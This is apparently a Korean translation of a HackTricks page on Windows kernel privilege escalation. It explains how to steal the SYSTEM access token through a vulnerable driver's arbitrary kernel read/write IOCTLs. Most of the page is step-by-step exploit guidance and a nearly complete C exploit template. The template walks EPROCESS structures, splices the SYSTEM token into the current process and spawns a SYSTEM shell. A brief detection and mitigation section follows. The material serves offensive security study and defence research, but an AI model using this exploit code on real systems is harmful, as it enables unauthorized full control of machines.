# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>Windows 커널 EoP: 임의 커널 읽기/쓰기로 토큰 탈취

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>개요

취약한 드라이버가 공격자에게 임의 커널 읽기 및/또는 쓰기 기능을 제공하는 IOCTL을 노출하는 경우, SYSTEM 액세스 토큰을 탈취해 NT AUTHORITY\SYSTEM 권한을 상승시키는 방법을 흔히 사용할 수 있습니다. 이 기법은 SYSTEM 프로세스의 EPROCESS에서 Token 포인터를 복사해 현재 프로세스의 EPROCESS에 넣습니다.<sup>[[2]](#references)</sup>

작동 원리:
- 각 프로세스에는 EPROCESS 구조체가 있으며, 여기에는 (다른 필드와 함께) Token이 포함됩니다(실제로는 토큰 객체를 가리키는 EX_FAST_REF).
- SYSTEM 프로세스(PID 4)는 모든 권한이 활성화된 토큰을 보유합니다.
- 현재 프로세스의 EPROCESS.Token을 SYSTEM 토큰 포인터로 바꾸면 현재 프로세스가 즉시 SYSTEM으로 실행됩니다.<sup>[[1]](#references)</sup>

> EPROCESS의 오프셋은 Windows 버전에 따라 다릅니다. 심볼을 사용해 동적으로 확인하거나 버전별 상수를 사용하세요. 또한 EPROCESS.Token은 EX_FAST_REF이며, 하위 3비트는 참조 횟수 플래그라는 점을 기억하세요.

## <span class="translation-source-anchor" id="high-level-steps"></span>상위 수준 단계

1) ntoskrnl.exe의 기본 주소를 찾고 PsInitialSystemProcess의 주소를 확인합니다.
   - 사용자 모드에서 NtQuerySystemInformation(SystemModuleInformation) 또는 EnumDeviceDrivers를 사용해 로드된 드라이버의 기본 주소를 가져옵니다.
   - (심볼 또는 리버스 엔지니어링으로 알아낸) PsInitialSystemProcess의 오프셋을 커널 기본 주소에 더해 해당 주소를 구합니다.
2) PsInitialSystemProcess에 저장된 포인터를 읽습니다 → 이는 SYSTEM의 EPROCESS를 가리키는 커널 포인터입니다.
3) SYSTEM EPROCESS에서 UniqueProcessId 및 ActiveProcessLinks 오프셋을 읽어 EPROCESS 구조체의 이중 연결 목록(ActiveProcessLinks.Flink/Blink)을 순회하며 UniqueProcessId가 GetCurrentProcessId()와 일치하는 EPROCESS를 찾습니다. 다음 두 항목을 모두 보관합니다:
   - EPROCESS_SYSTEM(SYSTEM용)
   - EPROCESS_SELF(현재 프로세스용)
4) SYSTEM 토큰 값을 읽습니다: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - 하위 3비트를 마스킹합니다: Token_SYS_masked = Token_SYS & ~0xF(일반적으로 빌드에 따라 ~0xF 또는 ~0x7이며, x64에서는 하위 3비트를 사용하므로 0xFFFFFFFFFFFFFFF8 마스크).
5) 옵션 A(일반적인 방법): 현재 토큰의 하위 3비트를 보존해 SYSTEM 포인터에 결합하면 내장된 참조 횟수가 일관되게 유지됩니다.
   - Token_ME = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) 커널 쓰기 기능을 사용해 Token_NEW를 (EPROCESS_SELF + TokenOffset)에 다시 씁니다.
7) 이제 현재 프로세스는 SYSTEM입니다. 원하는 경우 새 cmd.exe 또는 powershell.exe를 실행해 확인할 수 있습니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>의사 코드

아래는 취약한 드라이버의 IOCTL 두 개만 사용하는 기본 틀입니다. 하나는 커널에서 8바이트를 읽고, 다른 하나는 8바이트를 씁니다. 사용 중인 드라이버의 인터페이스에 맞게 바꾸세요.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- 오프셋: 대상의 PDB를 사용해 WinDbg의 `dt nt!_EPROCESS`를 실행하거나 런타임 심볼 로더를 사용해 올바른 오프셋을 확인하세요. 무작정 하드코딩하지 마세요.
- 마스크: x64에서 토큰은 EX_FAST_REF이며, 하위 3비트는 참조 횟수 비트입니다. 토큰의 기존 하위 비트를 유지하면 즉각적인 참조 횟수 불일치를 방지할 수 있습니다.
- 안정성: 현재 프로세스를 승격하는 편이 좋습니다. 수명이 짧은 도우미 프로세스를 승격하면 해당 프로세스가 종료될 때 SYSTEM 권한을 잃을 수 있습니다.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>탐지 및 완화
- 강력한 IOCTL을 노출하는 서명되지 않았거나 신뢰할 수 없는 타사 드라이버를 로드하는 것이 근본 원인입니다.
- 커널 드라이버 차단 목록(HVCI/CI), DeviceGuard, 공격 표면 감소 규칙을 사용하면 취약한 드라이버가 로드되는 것을 방지할 수 있습니다.
- EDR은 임의 읽기/쓰기를 수행하는 의심스러운 IOCTL 시퀀스와 토큰 교체를 감시할 수 있습니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [HTB Reaper: 포맷 문자열 정보 유출 + 스택 BOF → VirtualAlloc ROP(RCE) 및 커널 토큰 탈취](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows 커널 익스플로잇 개발(토큰 탈취 예제)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
